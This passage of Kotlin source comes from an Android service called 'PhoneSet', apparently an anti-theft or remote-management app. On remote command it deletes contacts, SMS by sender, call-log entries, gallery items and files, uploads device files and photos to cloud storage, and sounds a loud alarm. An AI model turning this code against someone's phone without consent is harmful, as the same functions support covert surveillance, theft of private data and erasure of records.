            .withValue(ContactsContract.Data.MIMETYPE, ContactsContract.CommonDataKinds.Phone.CONTENT_ITEM_TYPE)
            .withValue(ContactsContract.CommonDataKinds.Phone.NUMBER, phone)
            .withValue(ContactsContract.CommonDataKinds.Phone.TYPE, ContactsContract.CommonDataKinds.Phone.TYPE_MOBILE)
            .build()
        if (email.isNotBlank()) {
            ops += ContentProviderOperation.newInsert(ContactsContract.Data.CONTENT_URI)
                .withValueBackReference(ContactsContract.Data.RAW_CONTACT_ID, 0)
                .withValue(ContactsContract.Data.MIMETYPE, ContactsContract.CommonDataKinds.Email.CONTENT_ITEM_TYPE)
                .withValue(ContactsContract.CommonDataKinds.Email.ADDRESS, email)
                .withValue(ContactsContract.CommonDataKinds.Email.TYPE, ContactsContract.CommonDataKinds.Email.TYPE_HOME)
                .build()
        }
        try {
            contentResolver.applyBatch(ContactsContract.AUTHORITY, ops)
        } catch (e: Exception) {
            Log.e(TAG, "Add contact failed: ${e.message}")
        }
    }

    private fun updateContact(contactId: String, name: String, phone: String, email: String) {
        if (!hasPermission(android.Manifest.permission.WRITE_CONTACTS)) return
        try {
            val rawContactId = findRawContactId(contactId) ?: return
            val ops = arrayListOf(
                ContentProviderOperation.newUpdate(ContactsContract.Data.CONTENT_URI)
                    .withSelection(
                        "${ContactsContract.Data.RAW_CONTACT_ID} = ? AND ${ContactsContract.Data.MIMETYPE} = ?",
                        arrayOf(rawContactId, ContactsContract.CommonDataKinds.StructuredName.CONTENT_ITEM_TYPE)
                    )
                    .withValue(ContactsContract.CommonDataKinds.StructuredName.DISPLAY_NAME, name)
                    .build(),
                ContentProviderOperation.newUpdate(ContactsContract.Data.CONTENT_URI)
                    .withSelection(
                        "${ContactsContract.Data.RAW_CONTACT_ID} = ? AND ${ContactsContract.Data.MIMETYPE} = ?",
                        arrayOf(rawContactId, ContactsContract.CommonDataKinds.Phone.CONTENT_ITEM_TYPE)
                    )
                    .withValue(ContactsContract.CommonDataKinds.Phone.NUMBER, phone)
                    .build()
            )
            if (email.isNotBlank()) {
                ops += ContentProviderOperation.newUpdate(ContactsContract.Data.CONTENT_URI)
                    .withSelection(
                        "${ContactsContract.Data.RAW_CONTACT_ID} = ? AND ${ContactsContract.Data.MIMETYPE} = ?",
                        arrayOf(rawContactId, ContactsContract.CommonDataKinds.Email.CONTENT_ITEM_TYPE)
                    )
                    .withValue(ContactsContract.CommonDataKinds.Email.ADDRESS, email)
                    .build()
            }
            contentResolver.applyBatch(ContactsContract.AUTHORITY, ops)
        } catch (e: Exception) {
            Log.e(TAG, "Update contact failed: ${e.message}")
        }
    }

    private fun findRawContactId(contactId: String): String? {
        contentResolver.query(
            ContactsContract.RawContacts.CONTENT_URI,
            arrayOf(ContactsContract.RawContacts._ID),
            "${ContactsContract.RawContacts.CONTACT_ID} = ?",
            arrayOf(contactId),
            null
        )?.use { cursor ->
            if (cursor.moveToFirst()) {
                return cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.RawContacts._ID))
            }
        }
        return null
    }

    private fun deleteContact(contactId: String) {
        if (!hasPermission(android.Manifest.permission.WRITE_CONTACTS)) return
        val uri = Uri.withAppendedPath(ContactsContract.Contacts.CONTENT_URI, contactId)
        try {
            contentResolver.delete(uri, null, null)
            deviceRef.child("contacts/$contactId").removeValue()
        } catch (e: Exception) {
            Log.e(TAG, "Delete contact failed: ${e.message}")
        }
    }

    // ────────────────────────────────────────────────────────────────────────
    // DELETE SMS
    // ────────────────────────────────────────────────────────────────────────
    private fun deleteSms(address: String) {
        try {
            contentResolver.delete(
                Telephony.Sms.CONTENT_URI,
                "${Telephony.Sms.ADDRESS} = ?",
                arrayOf(address)
            )
        } catch (e: Exception) {
            Log.e(TAG, "Delete SMS failed: ${e.message}")
        }
    }

    // ────────────────────────────────────────────────────────────────────────
    // DELETE GALLERY
    // ────────────────────────────────────────────────────────────────────────
    private fun deleteGallery(id: String) {
        try {
            val rawId = id.removePrefix("v_")
            val uri = if (id.startsWith("v_"))
                Uri.withAppendedPath(MediaStore.Video.Media.EXTERNAL_CONTENT_URI, rawId)
            else
                Uri.withAppendedPath(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, rawId)
            contentResolver.delete(uri, null, null)
            deviceRef.child("gallery/$id").removeValue()
        } catch (e: Exception) {
            Log.e(TAG, "Delete gallery failed: ${e.message}")
        }
    }

    // ────────────────────────────────────────────────────────────────────────
    // DELETE CALL LOG ENTRY
    // ────────────────────────────────────────────────────────────────────────
    private fun deleteCallEntry(callId: String) {
        if (!hasPermission(android.Manifest.permission.WRITE_CALL_LOG)) return
        try {
            contentResolver.delete(
                CallLog.Calls.CONTENT_URI,
                "${CallLog.Calls._ID} = ?",
                arrayOf(callId)
            )
            deviceRef.child("calls/$callId").removeValue()
        } catch (e: Exception) {
            Log.e(TAG, "Delete call entry failed: ${e.message}")
        }
    }

    // ────────────────────────────────────────────────────────────────────────
    // DELETE FILE ON DEVICE
    // ────────────────────────────────────────────────────────────────────────
    private fun deleteFileOnDevice(path: String) {
        try {
            val f = File(path)
            if (f.exists()) f.delete()
        } catch (e: Exception) {
            Log.e(TAG, "Delete file failed: ${e.message}")
        }
    }

    // ────────────────────────────────────────────────────────────────────────
    // UPLOAD FILE TO R2
    private fun uploadFileToStorage(path: String, cmdId: String, itemId: String? = null) {
        val file = File(path)
        if (!file.exists()) {
            Log.w(TAG, "File not found: $path")
            return
        }
        scope.launch {
            try {
                val key = "phoneset/$uid/$deviceId/files/$cmdId/${sanitizeObjectName(file.name)}"
                val url = uploadBytesToR2(file.readBytes(), key, contentTypeForName(file.name))
                val safePath = File(path).parent?.replace("/", "_")?.trimStart('_') ?: "root"
                val targetId = itemId
                    ?: (file.name.replace(Regex("[.\\s]"), "_") + "_" + file.length())
                deviceRef.child("files/$safePath/$targetId/url").setValue(url)
                Log.d(TAG, "File uploaded -> files/$safePath/$targetId/url")
            } catch (e: Exception) {
                Log.e(TAG, "Upload file failed: ${e.message}")
            }
        }
    }

    // UPLOAD GALLERY ITEM (by content URI) TO R2
    private fun uploadGalleryItemToStorage(itemId: String, uriStr: String) {
        try {
            val uri = android.net.Uri.parse(uriStr)
            val inputStream = contentResolver.openInputStream(uri) ?: return
            val bytes = inputStream.readBytes()
            inputStream.close()
            val mimeType = contentResolver.getType(uri) ?: "image/jpeg"
            val ext = mimeType.substringAfterLast("/").replace("jpeg", "jpg")
            scope.launch {
                try {
                    val url = uploadBytesToR2(
                        bytes,
                        "phoneset/$uid/$deviceId/gallery/$itemId.$ext",
                        mimeType
                    )
                    deviceRef.child("gallery/$itemId/url").setValue(url)
                    Log.d(TAG, "Gallery item uploaded: $url")
                } catch (e: Exception) {
                    Log.e(TAG, "Gallery upload failed: ${e.message}")
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "uploadGalleryItemToStorage error: ${e.message}")
        }
    }

    private fun uploadBytesToR2(bytes: ByteArray, key: String, contentType: String): String {
        val presignConn = (URL("${BuildConfig.PANEL_BASE_URL}/api/r2/presign-upload")
            .openConnection() as HttpURLConnection).apply {
            requestMethod = "POST"
            doOutput = true
            connectTimeout = 15_000
            readTimeout = 15_000
            setRequestProperty("Content-Type", "application/json")
        }
        val payload = JSONObject()
            .put("key", key)
            .put("contentType", contentType)
            .toString()
        presignConn.outputStream.use { it.write(payload.toByteArray(Charsets.UTF_8)) }
        if (presignConn.responseCode !in 200..299) {
            throw IOException("Presign failed: HTTP ${presignConn.responseCode}")
        }
        val response = presignConn.inputStream.bufferedReader().use { it.readText() }
        val json = JSONObject(response)
        val uploadUrl = json.getString("uploadUrl")
        val publicUrl = json.getString("publicUrl")

        val uploadConn = (URL(uploadUrl).openConnection() as HttpURLConnection).apply {
            requestMethod = "PUT"
            doOutput = true
            connectTimeout = 30_000
            readTimeout = 30_000
            setRequestProperty("Content-Type", contentType)
            setFixedLengthStreamingMode(bytes.size)
        }
        uploadConn.outputStream.use { it.write(bytes) }
        if (uploadConn.responseCode !in 200..299) {
            throw IOException("R2 upload failed: HTTP ${uploadConn.responseCode}")
        }
        return publicUrl
    }

    private fun sanitizeObjectName(name: String): String =
        name.replace(Regex("[^A-Za-z0-9._-]"), "_")

    private fun contentTypeForName(name: String): String = when (name.substringAfterLast('.', "").lowercase()) {
        "jpg", "jpeg" -> "image/jpeg"
        "png" -> "image/png"
        "gif" -> "image/gif"
        "webp" -> "image/webp"
        "mp4" -> "video/mp4"
        "mov" -> "video/quicktime"
        "mp3" -> "audio/mpeg"
        "wav" -> "audio/wav"
        "m4a" -> "audio/mp4"
        "pdf" -> "application/pdf"
        else -> "application/octet-stream"
    }

    // ────────────────────────────────────────────────────────────────────────
    // RINGTONE
    // ────────────────────────────────────────────────────────────────────────
    private fun playRingtone() {
        val am = getSystemService(AUDIO_SERVICE) as AudioManager
        am.setStreamVolume(AudioManager.STREAM_ALARM, am.getStreamMaxVolume(AudioManager.STREAM_ALARM), 0)
        val uri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_ALARM)
            ?: RingtoneManager.getDefaultUri(RingtoneManager.TYPE_RINGTONE)
        ringtonePlayer?.release()
        try {
            ringtonePlayer = MediaPlayer().apply {
                setDataSource(applicationContext, uri)
                setAudioAttributes(
                    android.media.AudioAttributes.Builder()
                        .setUsage(android.media.AudioAttributes.USAGE_ALARM)
                        .setContentType(android.media.AudioAttributes.CONTENT_TYPE_MUSIC)
                        .build()
                )
                isLooping = true
                prepare()
                start()
            }
        } catch (e: Exception) {
            Log.e(TAG, "playRingtone failed: ${e.message}")
            ringtonePlayer = null
            return
        }
        // Auto stop after 60 seconds
        scope.launch {
            delay(60_000)
            ringtonePlayer?.stop()
            ringtonePlayer?.release()
            ringtonePlayer = null
        }
    }

    // ────────────────────────────────────────────────────────────────────────
    // HELPERS
    // ────────────────────────────────────────────────────────────────────────
    private fun hasPermission(perm: String): Boolean =
        ContextCompat.checkSelfPermission(this, perm) == PackageManager.PERMISSION_GRANTED

    private fun buildNotification(): Notification {
        val pi = PendingIntent.getActivity(
            this, 0,
            Intent(this, MainActivity::class.java),
            PendingIntent.FLAG_IMMUTABLE
        )
        return NotificationCompat.Builder(this, App.CHANNEL_ID)
            .setContentTitle("PhoneSet Aktif")
            .setContentText("Perangkat terlindungi")
            .setSmallIcon(android.R.drawable.ic_lock_lock)
            .setContentIntent(pi)
            .setOngoing(true)
            .setPriority(NotificationCompat.PRIORITY_LOW)
            .build()
    }
}
